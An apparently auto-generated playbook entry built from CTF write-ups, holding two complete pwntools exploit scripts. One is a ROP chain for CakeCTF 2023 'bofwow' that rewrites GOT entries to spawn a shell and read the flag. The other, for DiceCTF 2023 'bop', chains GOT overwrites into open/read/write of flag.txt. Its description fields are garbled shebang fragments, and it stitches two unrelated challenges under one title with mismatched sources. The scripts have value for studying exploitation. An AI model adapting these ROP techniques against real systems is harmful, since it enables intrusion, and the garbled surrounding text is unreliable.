# working.exploit

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-1BA58E8CC37481E3`
> Repository: nobodyisnobody/write-ups
> Original path: CakeCTF.2023/pwn/bofwow/working.exploit.py
> Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/CakeCTF.2023/pwn/bofwow/working.exploit.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `rop`
**Platform:** CakeCTF.2023
**Difficulty:** 

## Description

!/usr/bin/env python -*- coding: utf-8 -*- shortcuts in libc

## Concept

!/usr/bin/env python -*- coding: utf-8 -*- shortcuts in libc

## Objective

Use the documented working.exploit script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- working.exploit
- binary_exploitation
- Python

## Tools

python, pwntools

## Phases

### analysis: Review the documented script

!/usr/bin/env python -*- coding: utf-8 -*- shortcuts

**Expected:** The script's inputs and assumptions match the target.

### exploitation: working.exploit

Run the documented working.exploit script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *

context.update(arch="amd64", os="linux")
context.log_level = 'info'

exe = ELF("bofwow_patched")
libc = ELF("./libc.so.6")

# shortcuts
def sa(delim,data): return p.sendafter(delim,data)
def sla(delim,line): return p.sendlineafter(delim,line)
def sl(line): return p.sendline(line)

rop = ROP(exe)

host, port = "bofwow.2023.cakectf.com", "9003"

if args.REMOTE:
  p = remote(host,port)
else:
  p = process([exe.path])

gadget_add = 0x00000000004012bc # add dword ptr [rbp - 0x3d], ebx ; nop ; ret
set_rbx = 0x00000000004014c2 # mov rbx, dword ptr [rbp - 8] ; leave ; ret
pop_rbp = 0x00000000004012bd # pop rbp ; ret
add_rsp_8 = 0x0000000000401016 # add rsp, 8 ; ret
leave_ret = 0x00000000004013a3 # leave ; ret
ret = 0x40101a # ret

payload = p64(ret)
payload = payload.ljust(0x110, b'\x00')+p64(0x404710)+p64(0x4013ad)+p64(ret)*2
# overwrite vtable, to use it as a write primitive, will write the ret gadget to __stack_chk_fail got entry
payload += p64(0x404048)+p64(0x100)*3
sla('name? ', payload)
sla('you? ', str(0))

# write gadget on bss
payload = p64(0x40131b)
payload = payload.ljust(0x110, b'\x00')+p64(0x404708)+p64(0x4013ad)
sla('name? ', payload)
sla('you? ', str(0))
# write rbp on bss & pivot on bss
payload = p64(0x4047f0)
payload = payload.ljust(0x110, b'\x00')+p64(0x4046d8)+p64(leave_ret)
sla('name? ', payload)
sla('you? ', str(0))  

# overwrite return address of input:   std::cin >> _name & pivot on it
onegadget = 0xebdb3
# last payload set $rbx, change setbuf got entry to onegadget, & execute it to got shell
payload2 = p64(pop_rbp)+p64(0x404700)+p64(add_rsp_8)+p64(onegadget-libc.sym['setbuf'])+p64(set_rbx)+p64(pop_rbp)+p64(exe.got['setbuf']+0x3d)+p64(gadget_add)+p64(pop_rbp)+p64(0x404900)+p64(exe.sym['setbuf'])
sl(payload2)

sl('id; cat /flag*')

p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

### analysis: Review the documented script

!/usr/bin/env python -*- coding: utf-8 -*- shortcuts in libc

**Expected:** The script's inputs and assumptions match the target.

### exploitation: working.exploit

Run the documented working.exploit script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *

context.update(arch="amd64", os="linux")
context.log_level = 'info'

exe = ELF("bop_patched")
libc = ELF("./libc.so.6")

# shortcuts
def sla(delim,line): return p.sendlineafter(delim,line)
def sl(line): return p.sendline(line)

host, port = "mc.ax", "30284"

if args.REMOTE:
  p = remote(host,port)
else:
  p = process([exe.path])

gadget_add = 0x00000000004011fc # add dword ptr [rbp - 0x3d], ebx ; nop ; ret
set_csu = 0x00000000004013ca # pop rbx/etc...
call_csu = 0x4013b0
pop_rdi = 0x00000000004013d3
pop_rsi = 0x00000000004013d1
# in libc
rop = ROP(libc)
syscall_ret = rop.find_gadget(['syscall', 'ret'])[0]
pop_rax = rop.find_gadget(['pop rax', 'ret'])[0]

def add_gadget(address, val):
  global gadget_add
  global set_csu
  return p64(set_csu)+p64(val & 0xffffffff)+p64(address+0x3d)+p64(0)*4+p64(gadget_add)

def csucall(func,arg1,arg2,arg3):
  return p64(set_csu)+p64(0)+p64(1)+p64(arg1)+p64(arg2)+p64(arg3)+p64(func)+p64(call_csu)+p64(0)*7

payload = b'A'*0x20+p64(0xdeadbeef)
# write filename at 0x404100 (in bss)
payload += p64(pop_rdi)+p64(0x404100)+p64(exe.sym['gets'])
# change gets got entry to pop rax
payload += add_gadget(exe.got['gets'], pop_rax - libc.sym['gets'])
# change printf got entry to syscall/ret
payload += add_gadget(exe.got['printf'], syscall_ret - libc.sym['printf'])
# pop rax/ open('filename', 0)
payload += p64(exe.sym['gets'])+p64(2)+csucall(exe.got['printf'],0x404100,0,0)

# read flag in bss at 0x404200
payload += add_gadget(exe.got['setbuf'], libc.sym['read'] - libc.sym['setbuf'])
payload += csucall(exe.got['setbuf'],3,0x404200,64)
# write back flag to stdout
payload += add_gadget(exe.got['setbuf'], libc.sym['write'] - libc.sym['read'])
payload += csucall(exe.got['setbuf'],1,0x404200,64)
# exit
payload += p64(exe.sym['exit'])

sla('bop? ', payload)
sl('flag.txt')

p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `nobodyisnobody/write-ups`
- Path: `CakeCTF.2023/pwn/bofwow/working.exploit.py`
- Commit: `b9cec85168dd73a9e9329b44420024c64f48b8c1`
- URL: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/CakeCTF.2023/pwn/bofwow/working.exploit.py
- Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/DiceCTF.2023/pwn/bop/working.exploit.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
